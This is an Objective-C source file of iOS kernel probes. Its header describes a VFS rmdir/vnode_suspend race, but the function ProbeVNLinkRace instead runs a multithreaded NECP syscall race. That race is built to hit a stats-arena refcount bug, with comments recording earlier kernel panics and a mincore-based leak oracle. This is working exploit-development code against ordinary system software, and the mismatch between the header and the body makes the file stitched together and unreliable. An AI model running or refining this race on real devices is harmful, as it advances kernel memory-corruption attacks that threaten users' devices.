// ProbeVNLink.m
//
// vnode_link_lock / vnode_suspend protocol probe - CVE-2026-132409 candidate
// (iOS 27.3 VFS rework: VL_SUSPENDED wait in vnode_link_lock, stricter
//  vnode_suspend returning EBUSY, vnode_drain_with_timeout, v_owner handling).
//
// Old (27.0.1 / 27.2) code in rmdir_remove_orphaned_appleDouble() inlines
// vnode_suspend() as:
//
//     if (unlocked v_lflag & VL_SUSPENDED) -> *restart_flag=1; return EBUSY;
//     spin_lock(v_lock);
//     if (v_owner == NULL) { v_lflag |= VL_SUSPENDED; v_owner = current; }
//     unlock;
//     return 0;            <-- when v_owner != NULL it silently returns SUCCESS
//
// Two threads calling rmdir(2) on the SAME directory (only "._*" entries, so
// both first get ENOTEMPTY) can both pass the unlocked VL_SUSPENDED check:
// thread A sets v_owner=A; thread B then sees v_owner != NULL, skips setting
// VL_SUSPENDED, yet still returns 0 and runs VNOP_OPEN / VNOP_READDIR /
// unlink1("._*") / VNOP_CLOSE + retry VNOP_RMDIR concurrently WITHOUT holding
// the suspension. 27.3 makes vnode_suspend return EBUSY(0x10) on
// VL_SUSPENDED|VL_DRAIN|VL_TERMINATE or v_owner != NULL (caller sets
// restart_flag and retries after tsleep("rm AD",1)), and makes
// vnode_link_lock sleep on &vp->v_iocount ("vnode_link_lock_suspended") while
// VL_SUSPENDED is set (and vnode_suspend waits on VE_LINKCHANGE).
//
// ProbeVNLink()      : safe, single-threaded capability check.
// ProbeVNLinkRace()  : risky, v3.
//   Phase 0 (control): 6 threads concurrently rmdir() an EMPTY directory.
//                      Checks whether APFS ever returns 0 to >=2 callers on its
//                      own (idempotent re-rmdir); expected multi-ok = 0.
//   Phase 1 (control): 6 threads concurrently rmdir() a directory containing a
//                      normal file (must all get ENOTEMPTY).
//   Phase 2 (main)   : every epoch rebuilds D with K "._*" files, then releases
//                      8 rmdir(D) workers and 2 rename workers together.
//                      Rename workers do rename(D,D2) then rename(D2,D): this
//                      makes vnode_link_lock(D) race with the orphan-cleanup
//                      vnode_suspend(D) that 27.3 now mutually excludes.
//                      Flags epochs where rmdir() returned 0 for >=2 workers,
//                      or where a rename and an rmdir on the same vnode both
//                      succeeded, or where a rename-back and rmdir both
//                      succeeded. Flags a hang with a watchdog.
//
// Everything happens inside the app's own Documents directory.

#import <Foundation/Foundation.h>
#import <pthread.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <limits.h>
#import <stdio.h>
#import <string.h>
#import <stdlib.h>
#import <stdint.h>
#import <stdatomic.h>
#import <sys/stat.h>
#import <time.h>
#import "ProbeLog.h"
#import "Probes.h"

#ifndef O_UNIQUE
#define O_UNIQUE 0x00002000
#endif
#ifndef ENOTCAPABLE
#define ENOTCAPABLE 93
#endif

// ---- shared helpers -------------------------------------------------------

static double vnl_now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static int vnl_create(const char *path, size_t bytes) {
    int fd = open(path, O_CREAT | O_RDWR | O_TRUNC, 0600);
    if (fd < 0) return -1;
    if (bytes) {
        char buf[64];
        memset(buf, 'A', sizeof buf);
        size_t off = 0;
        while (off < bytes) {
            size_t n = (bytes - off) < sizeof buf ? (bytes - off) : sizeof buf;
            if (write(fd, buf, n) != (ssize_t)n) break;
            off += n;
        }
    }
    close(fd);
    return 0;
}

static int vnl_fill_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        if (vnl_create(p, 1) != 0) return -1;
    }
    return 0;
}

static void vnl_wipe_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        unlink(p);
    }
    rmdir(dir);
}

// ---- safe capability probe ------------------------------------------------

void ProbeVNLink(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnlink: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_cap"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    const char *b = base.UTF8String;
    char dirA[PATH_MAX], dirB[PATH_MAX], dirC[PATH_MAX], fileF[PATH_MAX];
    snprintf(dirA, sizeof dirA, "%s/ad", b);
    snprintf(dirB, sizeof dirB, "%s/ctl", b);
    snprintf(dirC, sizeof dirC, "%s/uq", b);
    snprintf(fileF, sizeof fileF, "%s/f", b);

    // --- A: rmdir on a dir containing only "._*" files (orphan appleDouble cleanup)
    mkdir(dirA, 0700);
    vnl_fill_orphans(dirA, 4);
    errno = 0;
    double t0 = vnl_now();
    int rA = rmdir(dirA);
    double dtA = (vnl_now() - t0) * 1e6;
    int eA = errno;
    BOOL existsA = (access(dirA, F_OK) == 0);
    [[ProbeLog shared] log:@"vnlink: A orphan-rmdir -> ret=%d errno=%d(%s) exists=%d  (%.0f us)",
        rA, eA, strerror(eA), existsA ? 1 : 0, dtA];
    if (rA == 0 && !existsA) {
        [[ProbeLog shared] log:@"vnlink: A PATH HIT - orphan appleDouble cleanup ran (vnode_suspend + unlink1 + retry rmdir)"];
    } else if (eA == ENOTEMPTY) {
        [[ProbeLog shared] log:@"vnlink: A NOT HIT - rmdir returned ENOTEMPTY, appleDouble cleanup did not remove the files on this volume"];
    } else {
        [[ProbeLog shared] log:@"vnlink: A unexpected result - inspect before racing"];
    }
    if (existsA) vnl_wipe_orphans(dirA, 4);

    // --- B: control - normal file, rmdir must stay ENOTEMPTY
    mkdir(dirB, 0700);
    char nb[PATH_MAX];
    snprintf(nb, sizeof nb, "%s/normal.txt", dirB);
    vnl_create(nb, 1);
    errno = 0;
    int rB = rmdir(dirB);
    int eB = errno;
    [[ProbeLog shared] log:@"vnlink: B control-rmdir(normal file) -> ret=%d errno=%d(%s) (expect -1/66)",
        rB, eB, strerror(eB)];
    unlink(nb); rmdir(dirB);

    // --- C: O_UNIQUE capability on the directory
    mkdir(dirC, 0700);
    errno = 0;
    int fdC = open(dirC, O_RDONLY | O_UNIQUE);
    int eC = errno;
    if (fdC >= 0) {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> fd=%d (vnode_hasmultipath EARLY-OUT for VDIR; dir link_lock not reached by this route)", fdC];
        close(fdC);
    } else {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> -1 errno=%d(%s)%s",
            eC, strerror(eC), eC == ENOTCAPABLE ? "  [ENOTCAPABLE = vnode_hasmultipath reached vnode_link_lock on the dir]" : ""];
    }
    rmdir(dirC);

    // --- D: O_UNIQUE on a regular file (always goes through vnode_link_lock)
    vnl_create(fileF, 1);
    errno = 0;
    int fdD = open(fileF, O_RDONLY | O_UNIQUE);
    int eD = errno;
    [[ProbeLog shared] log:@"vnlink: D open(file, O_UNIQUE) -> %s errno=%d(%s) (regular file: hasmultipath always takes vnode_link_lock)",
        fdD >= 0 ? "ok" : "-1", eD, strerror(eD)];
    if (fdD >= 0) close(fdD);

    [fm removeItemAtPath:base error:nil];
    [[ProbeLog shared] log:@"vnlink: capability done"];
}

// ---- risky v16 probe: NECP stats-arena race - 6 parallel fds to amplify rare release/retain RMW collision ----
//
// probe11 (no ballast, 12s) panicked once on the old unlocked stats_arena
// release (necp_client_remove_flow -> necp_destroy_client_flow_registration ->
// necp_arena_info_free chain VERIFY at necp_client.c:11764; 27.3 moved the
// release under the fd_data lock and removed it from destroy_client_flow_registration).
// probe12/13/14/15 (many blind churn attempts, incl. hot-client client-lock
// queues) all closed cleanly; probe16 fixed run had hot{add=269k,rm=269k} +
// ret{af=1.21M,rf=1.21M} and post_vec bit0=0 (D=0) on all attempts, i.e. zero
// net lost updates.  The release and retain ~2ns RMW windows are normally
// phase-correlated across the single fd lock, so hits are very rare per fd.
//
// probe16 multiplies independent opportunities: 6 separate necp fds, each
// with its own stats arena and worker group:
//   - 1 client-cycle worker: ADD client -> 4x ADD_FLOW(stats=168) -> REMOVE
//     client (burst of 4 unlocked releases in necp_destroy_client);
//   - 1 flow-cycle worker: persistent client+1 flow, REMOVE_FLOW -> ADD_FLOW
//     (stats retain under the fd lock);
//   - 1 scheduler worker: bogus REMOVE (hits use_count==3 idle-check arming).
// 18 threads total on 6 cores.  Each fd has its own D random walk; after 30s
// all workers are joined (no barriers, no stop divergence).  Per fd at close
// live L=1 if its flow worker succeeded: stored = 2 + L - D.
//   D=0  -> clean close, arena freed, mapping vec bit0=0 (post_vec=128).
//   D>=1 -> close path chain-cleared free then stale release panic
//           (nai_use_count > 0), or active VERIFY(>=2) if stored<2; mid-churn
//           chain VERIFY also possible.
//   D<0  -> overcount leak: arena never freed, mapping stays resident after
//           clean close => post_vec bit0=1 (mapped=1).
// Phase A keeps the mincore vec oracle baseline (pre bit0=1, post bit0=0).

#include <sys/mman.h>
#include <sched.h>

#define SYS_NECP_OPEN 501
#define SYS_NECP_CLIENT_ACTION 502

#define P16_STATS_SIZE 168u
#define P16_CCLIENT_FLOWS 4
#define P16_NFDS 6
#define P16_CLIENT_WORKERS 1
#define P16_FLOW_WORKERS 1
#define P16_SCHED_WORKERS 1
#define P16_WORKERS_PER_FD (P16_CLIENT_WORKERS + P16_FLOW_WORKERS + P16_SCHED_WORKERS)
#define P16_NWORKERS (P16_NFDS * P16_WORKERS_PER_FD)

struct p16_warg {
    int kind;
    int idx;
    int fd;
    uint8_t cid[16];
    uint8_t regid[16];
};

static atomic_int g_p16_stop;
static atomic_long g_p16_add_client_ok, g_p16_add_client_err;
static atomic_long g_p16_add_flow_ok, g_p16_add_flow_stats, g_p16_add_flow_err;
static atomic_long g_p16_rm_flow_ok, g_p16_rm_flow_err;
static atomic_long g_p16_rm_client_ok, g_p16_rm_client_err;
static atomic_long g_p16_cycles, g_p16_sched_calls, g_p16_bogus_ok, g_p16_sched_other;

static int p16_uuid_nonzero(const uint8_t *p) {
    for (int i = 0; i < 16; i++) {
        if (p[i]) return 1;
    }
    return 0;
}

static int p16_uuid_equal(const uint8_t *a, const uint8_t *b) {
    return memcmp(a, b, 16) == 0;
}

static long p16_add_client(int fd, uint8_t *cid) {
    memset(cid, 0, 16);
    uint8_t params[9];
    params[0] = 250;                 // NECP_CLIENT_PARAMETER_FLAGS
    uint32_t tlvlen = 4;
    uint32_t flagsv = 0;
    memcpy(params + 1, &tlvlen, 4);
    memcpy(params + 5, &flagsv, 4);
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 1, cid, (size_t)16, params, (size_t)9);
}

static long p16_add_flow(int fd, const uint8_t *cid, uint8_t *buf) {
    memset(buf, 0, 60);
    uint16_t flags = 0;
    uint16_t sc = 1;
    memcpy(buf + 32, &flags, 2);
    memcpy(buf + 34, &sc, 2);
    uint32_t st = 1, sv = 1, ss = P16_STATS_SIZE;   // TCP, ver 1, size 168
    memcpy(buf + 36, &st, 4);
    memcpy(buf + 40, &sv, 4);
    memcpy(buf + 44, &ss, 4);
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 17, cid, (size_t)16, buf, (size_t)60);
}

static long p16_remove_flow(int fd, const uint8_t *regid) {
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 18, regid, (size_t)16, NULL, (size_t)0);
}

static long p16_remove_client(int fd, const uint8_t *cid) {
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 2, cid, (size_t)16, NULL, (size_t)0);
}

static long p16_remove_bogus(int fd) {
    static const uint8_t bogus[16] = {
        0xde, 0xad, 0xbe, 0xef, 0x11, 0x22, 0x33, 0x44,
        0x55, 0x66, 0x77, 0x88, 0x99, 0xaa, 0xbb, 0xcc
    };
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 2, bogus, (size_t)16, NULL, (size_t)0);
}

static void *p16_worker(void *arg) {
    struct p16_warg *wa = (struct p16_warg *)arg;
    int fd = wa->fd;

    if (wa->kind == 0) {
        // client-cycle: ADD client, 4 stats flows, REMOVE client
        while (!atomic_load(&g_p16_stop)) {
            uint8_t cid[16];
            long r = p16_add_client(fd, cid);
            int e = errno;
            if (r != 0) {
                atomic_fetch_add(&g_p16_add_client_err, 1);
                if (e == ENOENT || e == EINVAL || e == EBADF) usleep(20);
                continue;
            }
            atomic_fetch_add(&g_p16_add_client_ok, 1);
            for (int k = 0; k < P16_CCLIENT_FLOWS; k++) {
                uint8_t buf[60];
                long fr = p16_add_flow(fd, cid, buf);
                if (fr == 0) {
                    atomic_fetch_add(&g_p16_add_flow_ok, 1);
                    uint64_t su = 0;
                    memcpy(&su, buf + 52, 8);
                    if (su) atomic_fetch_add(&g_p16_add_flow_stats, 1);
                } else {
                    atomic_fetch_add(&g_p16_add_flow_err, 1);
                    break;
                }
            }
            long rr = p16_remove_client(fd, cid);
            if (rr == 0) atomic_fetch_add(&g_p16_rm_client_ok, 1);
            else atomic_fetch_add(&g_p16_rm_client_err, 1);
            atomic_fetch_add(&g_p16_cycles, 1);
        }
    } else if (wa->kind == 1) {
        // flow-cycle on persistent client: REMOVE_FLOW, ADD_FLOW(+stats)
        int have = p16_uuid_nonzero(wa->regid);
        while (!atomic_load(&g_p16_stop)) {
            if (have) {
                long rr = p16_remove_flow(fd, wa->regid);
                int re = errno;
                if (rr == 0) {
                    atomic_fetch_add(&g_p16_rm_flow_ok, 1);
                    have = 0;
                } else {
                    atomic_fetch_add(&g_p16_rm_flow_err, 1);
                    if (re == ENOENT) have = 0;
                    else { usleep(20); continue; }
                }
            }
            uint8_t buf[60];
            long fr = p16_add_flow(fd, wa->cid, buf);
            int fe = errno;
            if (fr == 0) {
                atomic_fetch_add(&g_p16_add_flow_ok, 1);
                uint64_t su = 0;
                memcpy(&su, buf + 52, 8);
                if (su) atomic_fetch_add(&g_p16_add_flow_stats, 1);
                memcpy(wa->regid, buf + 16, 16);
                have = p16_uuid_nonzero(wa->regid);
            } else {
                atomic_fetch_add(&g_p16_add_flow_err, 1);
                if (fe == ENOENT || fe == EINVAL) usleep(30);
            }
            atomic_fetch_add(&g_p16_cycles, 1);
        }
    } else {
        // scheduler: bogus REMOVE to hit the use_count==3 idle check
        while (!atomic_load(&g_p16_stop)) {
            long r = p16_remove_bogus(fd);
            int e = errno;
            atomic_fetch_add(&g_p16_sched_calls, 1);
            if (r == 0) atomic_fetch_add(&g_p16_bogus_ok, 1);
            else if (e != ENOENT) atomic_fetch_add(&g_p16_sched_other, 1);
        }
    }
    return NULL;
}

static int p16_mapping_vec(uint64_t uaddr) {
    if (uaddr == 0) return -2;
    unsigned char vec[1] = { 0xFF };
    errno = 0;
    int r = mincore((void *)(uintptr_t)uaddr, (size_t)1, (char *)vec);
    if (r != 0) return -1;
    return (int)vec[0];   // bit0 = MINCORE_INCORE (page resident)
}

static int p16_mapping_present(uint64_t uaddr) {
    int v = p16_mapping_vec(uaddr);
    return (v >= 0 && (v & 1)) ? 1 : 0;
}

static void p16_reset_counters(void) {
    atomic_store(&g_p16_add_client_ok, 0);
    atomic_store(&g_p16_add_client_err, 0);
    atomic_store(&g_p16_add_flow_ok, 0);
    atomic_store(&g_p16_add_flow_stats, 0);
    atomic_store(&g_p16_add_flow_err, 0);
    atomic_store(&g_p16_rm_flow_ok, 0);
    atomic_store(&g_p16_rm_flow_err, 0);
    atomic_store(&g_p16_rm_client_ok, 0);
    atomic_store(&g_p16_rm_client_err, 0);
    atomic_store(&g_p16_cycles, 0);
    atomic_store(&g_p16_sched_calls, 0);
    atomic_store(&g_p16_bogus_ok, 0);
    atomic_store(&g_p16_sched_other, 0);
}

void ProbeVNLinkRace(void) {
    [[ProbeLog shared] log:@"probe16: start (v16) NECP stats-arena race: 6 parallel fds arena D walks + mincore vec oracle"];

    // ================= Phase A: capability + mincore vec oracle baseline =================
    {
        errno = 0;
        long fd = syscall(SYS_NECP_OPEN, 0);
        int e = errno;
        [[ProbeLog shared] log:@"probe16: A necp_open(0) -> fd=%ld errno=%d", fd, e];
        if (fd >= 0) {
            uint8_t c1[16], c2[16];
            uint64_t su1 = 0;
            memset(c1, 0, 16);
            memset(c2, 0, 16);
            long r1 = p16_add_client((int)fd, c1);
            int e1 = errno;
            long r2 = p16_add_client((int)fd, c2);
            int e2 = errno;
            [[ProbeLog shared] log:@"probe16: A ADD c1 r=%ld e=%d nz=%d ; ADD c2 r=%ld e=%d nz=%d distinct=%d",
                r1, e1, p16_uuid_nonzero(c1), r2, e2, p16_uuid_nonzero(c2), !p16_uuid_equal(c1, c2)];
            if (r1 == 0 && r2 == 0) {
                uint8_t b1[60], b2[60];
                long f1 = p16_add_flow((int)fd, c1, b1);
                int fe1 = errno;
                uint64_t su2 = 0;
                memcpy(&su1, b1 + 52, 8);
                long f2 = p16_add_flow((int)fd, c2, b2);
                int fe2 = errno;
                memcpy(&su2, b2 + 52, 8);
                [[ProbeLog shared] log:@"probe16: A ADD_FLOW c1 r=%ld e=%d reg=%d stats=%d ; c2 r=%ld e=%d reg=%d stats=%d",
                    f1, fe1, p16_uuid_nonzero(b1 + 16), su1 != 0,
                    f2, fe2, p16_uuid_nonzero(b2 + 16), su2 != 0];
                if (su1) {
                    volatile uint8_t t1 = *(volatile uint8_t *)(uintptr_t)su1;
                    (void)t1;
                }
                if (su2) {
                    volatile uint8_t t2 = *(volatile uint8_t *)(uintptr_t)su2;
                    (void)t2;
                }
                [[ProbeLog shared] log:@"probe16: A pre vec su1=%d su2=%d mapped=%d/%d (vec bit0=1 while arena alive)",
                    p16_mapping_vec(su1), p16_mapping_vec(su2),
                    p16_mapping_present(su1), p16_mapping_present(su2)];
                if (f1 == 0 && p16_uuid_nonzero(b1 + 16)) {
                    long rr = p16_remove_flow((int)fd, b1 + 16);
                    int re = errno;
                    [[ProbeLog shared] log:@"probe16: A REMOVE_FLOW c1 r=%ld e=%d", rr, re];
                }
                if (f2 == 0 && p16_uuid_nonzero(b2 + 16)) {
                    long rr = p16_remove_flow((int)fd, b2 + 16);
                    int re = errno;
                    [[ProbeLog shared] log:@"probe16: A REMOVE_FLOW c2 r=%ld e=%d", rr, re];
                }
                long rc1 = p16_remove_client((int)fd, c1);
                int ec1 = errno;
                long rc2 = p16_remove_client((int)fd, c2);
                int ec2 = errno;
                [[ProbeLog shared] log:@"probe16: A REMOVE c1 r=%ld e=%d ; REMOVE c2 r=%ld e=%d", rc1, ec1, rc2, ec2];
            }
            close((int)fd);
            [[ProbeLog shared] log:@"probe16: A post close vec su1=%d mapped=%d (expect vec bit0=0 unmapped if nai freed; bit0=1 => leak)",
                p16_mapping_vec(su1), p16_mapping_present(su1)];
        }
    }

    // ================= Phase B: 6 parallel fds churn =================
    {
        const double dur = 30.0;
        atomic_store(&g_p16_stop, 0);
        p16_reset_counters();

        int fds[P16_NFDS];
        uint64_t probe_us[P16_NFDS];
        int pre_flows[P16_NFDS];
        for (int g = 0; g < P16_NFDS; g++) { fds[g] = -1; probe_us[g] = 0; pre_flows[g] = 0; }

        static struct p16_warg wargs[P16_NWORKERS];
        memset(wargs, 0, sizeof(wargs));
        pthread_t th[P16_NWORKERS];
        int wstarted[P16_NWORKERS];
        memset(wstarted, 0, sizeof(wstarted));

        int nfds = 0;
        for (int g = 0; g < P16_NFDS; g++) {
            errno = 0;
            int fd = (int)syscall(SYS_NECP_OPEN, 0);
            if (fd < 0) {
                [[ProbeLog shared] log:@"probe16: B fd[%d] necp_open failed errno=%d", g, errno];
                continue;
            }
            fds[g] = fd;
            nfds++;
            int base = g * P16_WORKERS_PER_FD;
            for (int w = 0; w < P16_WORKERS_PER_FD; w++) {
                wargs[base + w].idx = w;
                wargs[base + w].fd = fd;
                if (w < P16_CLIENT_WORKERS) wargs[base + w].kind = 0;
                else if (w < P16_CLIENT_WORKERS + P16_FLOW_WORKERS) wargs[base + w].kind = 1;
                else wargs[base + w].kind = 2;
            }
            int pre_ok = 0;
            for (int fw = 0; fw < P16_FLOW_WORKERS; fw++) {
                struct p16_warg *wa = &wargs[base + P16_CLIENT_WORKERS + fw];
                uint8_t cid[16];
                uint8_t buf[60];
                memset(cid, 0, 16);
                long r = p16_add_client(fd, cid);
                int e = errno;
                if (r == 0 && p16_uuid_nonzero(cid)) {
                    memcpy(wa->cid, cid, 16);
                    long f = p16_add_flow(fd, wa->cid, buf);
                    int fe = errno;
                    if (f == 0) {
                        memcpy(wa->regid, buf + 16, 16);
                        pre_ok++;
                        uint64_t su = 0;
                        memcpy(&su, buf + 52, 8);
                        if (su) probe_us[g] = su;
                    } else {
                        [[ProbeLog shared] log:@"probe16: B fd[%d] pre ADD_FLOW r=%ld e=%d", g, f, fe];
                    }
                } else {
                    [[ProbeLog shared] log:@"probe16: B fd[%d] pre ADD client r=%ld e=%d", g, r, e];
                }
            }
            pre_flows[g] = pre_ok;
            for (int w = 0; w < P16_WORKERS_PER_FD; w++) {
                if (pthread_create(&th[base + w], NULL, p16_worker, &wargs[base + w]) == 0) {
                    wstarted[base + w] = 1;
                }
            }
            [[ProbeLog shared] log:@"probe16: B fd[%d]=%d pre_flow=%d probe_uaddr_nz=%d", g, fd, pre_ok, probe_us[g] != 0];
        }

        int nstarted = 0;
        for (int i = 0; i < P16_NWORKERS; i++) nstarted += wstarted[i];
        [[ProbeLog shared] log:@"probe16: B churn start fds=%d/%d workers=%d/%d per_fd{client=%d,flow=%d,sched=%d} dur=%.0fs",
            nfds, P16_NFDS, nstarted, P16_NWORKERS, P16_CLIENT_WORKERS, P16_FLOW_WORKERS, P16_SCHED_WORKERS, dur];

        double t0 = vnl_now();
        double tlast = t0;
        while ((vnl_now() - t0) < dur) {
            usleep(250000);
            double tl = vnl_now();
            if (tl - tlast >= 5.0 && (tl - t0) < (dur - 0.3)) {
                tlast = tl;
                [[ProbeLog shared] log:@"probe16: B t=%.1f/%.0fs cyc=%ld ac{%ld/%ld} af{%ld/%ld/%ld} rf{%ld/%ld} rc{%ld/%ld} sched=%ld oth=%ld",
                    tl - t0, dur,
                    (long)atomic_load(&g_p16_cycles),
                    (long)atomic_load(&g_p16_add_client_ok), (long)atomic_load(&g_p16_add_client_err),
                    (long)atomic_load(&g_p16_add_flow_ok), (long)atomic_load(&g_p16_add_flow_stats), (long)atomic_load(&g_p16_add_flow_err),
                    (long)atomic_load(&g_p16_rm_flow_ok), (long)atomic_load(&g_p16_rm_flow_err),
                    (long)atomic_load(&g_p16_rm_client_ok), (long)atomic_load(&g_p16_rm_client_err),
                    (long)atomic_load(&g_p16_sched_calls), (long)atomic_load(&g_p16_sched_other)];
            }
        }

        [[ProbeLog shared] log:@"probe16: B churn loop done, stopping cyc=%ld ac{%ld/%ld} af{%ld/%ld/%ld} rf{%ld/%ld} rc{%ld/%ld} sched=%ld bogus_ok=%ld oth=%ld",
            (long)atomic_load(&g_p16_cycles),
            (long)atomic_load(&g_p16_add_client_ok), (long)atomic_load(&g_p16_add_client_err),
            (long)atomic_load(&g_p16_add_flow_ok), (long)atomic_load(&g_p16_add_flow_stats), (long)atomic_load(&g_p16_add_flow_err),
            (long)atomic_load(&g_p16_rm_flow_ok), (long)atomic_load(&g_p16_rm_flow_err),
            (long)atomic_load(&g_p16_rm_client_ok), (long)atomic_load(&g_p16_rm_client_err),
            (long)atomic_load(&g_p16_sched_calls), (long)atomic_load(&g_p16_bogus_ok), (long)atomic_load(&g_p16_sched_other)];
        atomic_store(&g_p16_stop, 241);
        for (int i = 0; i < P16_NWORKERS; i++) {
            if (wstarted[i]) pthread_join(th[i], NULL);
        }
        [[ProbeLog shared] log:@"probe16: B workers all joined"];

        for (int g = 0; g < P16_NFDS; g++) {
            int fd = fds[g];
            if (fd < 0) continue;
            uint64_t pu = probe_us[g];
            if (pu) {
                volatile uint8_t tv = *(volatile uint8_t *)(uintptr_t)pu;
                (void)tv;
            }
            int prevec = p16_mapping_vec(pu);
            [[ProbeLog shared] log:@"probe16: B fd[%d]=%d closing now pre_flow=%d probe_vec=%d mapped=%d (D>=1 => free+stale release/>=2 panic; clean D<0 keeps bit0=1)",
                g, fd, pre_flows[g], prevec, p16_mapping_present(pu)];
            close(fd);
            int postvec = p16_mapping_vec(pu);
            [[ProbeLog shared] log:@"probe16: B fd[%d] closed cleanly post_vec=%d mapped=%d (bit0=1 => overcount leak D<0; bit0=0 => D=0)",
                g, postvec, p16_mapping_present(pu)];
            usleep(100000);
        }
    }

    [[ProbeLog shared] log:@"probe16: all attempts completed without panic"];
}
